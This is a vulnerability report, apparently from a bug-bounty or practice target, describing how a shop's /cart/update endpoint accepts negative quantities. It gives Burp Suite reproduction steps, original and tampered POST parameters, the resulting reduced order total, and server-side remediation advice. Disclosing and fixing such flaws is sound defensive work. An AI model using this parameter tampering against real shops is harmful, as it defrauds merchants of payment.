## Title
Negative Quantity Manipulation Allows Reduction of Checkout Total

## Description
**Affected URL:** https://controlzone.pwnedbox.site/

The cart update functionality accepts negative product quantities without proper validation. By changing the `quantity` parameter to `-2`, an attacker can generate a negative subtotal and reduce the final checkout amount.

## Steps to Reproduce
1. Log in and add products to the cart.
2. Intercept the `/cart/update` request using Burp Suite.
3. Change `quantity=1` to `quantity=-2`.
4. Forward the modified request and observe the negative subtotal.
5. Complete checkout and verify the reduced order total.

## POC (Proof of Concept)

**HTTP Method:** POST

**Endpoint:** `/cart/update`

**Original Request Parameter:**
```http
_csrf=feeb7962296af59ff5ee096d0906fef9&product_id=2&quantity=1
```

**Modified Request Parameter:**
```http
_csrf=feeb7962296af59ff5ee096d0906fef9&product_id=2&quantity=-2
```

**Observed Result:**
- The application accepted the negative quantity (`-2`).
- The product subtotal became **-₹1,958**.
- The cart total was reduced to **₹341**.
- Checkout completed successfully, generating **Order #1016** with a payment confirmation of ₹341.

**Screenshot:**

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/1916bc94-f103-4840-82a9-80e7d4ff0de6" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/2414440f-1850-4ea4-85cd-e9d3bcc54767" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/bbba75b8-6388-4539-8089-140bd6da2e85" />

<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/33e03f31-fd80-415a-a05a-64b95fea0a25" />

## Impact
- Manipulation of cart totals through negative quantities.
- Potential financial loss due to incorrect order calculations.
- Products may be purchased at an artificially reduced total.

## Remediation
1. Reject zero and negative quantities through server-side validation.
2. Enforce a valid quantity range for every cart item.
3. Calculate subtotals and order totals exclusively on the server.
4. Revalidate cart data before order creation and payment processing.
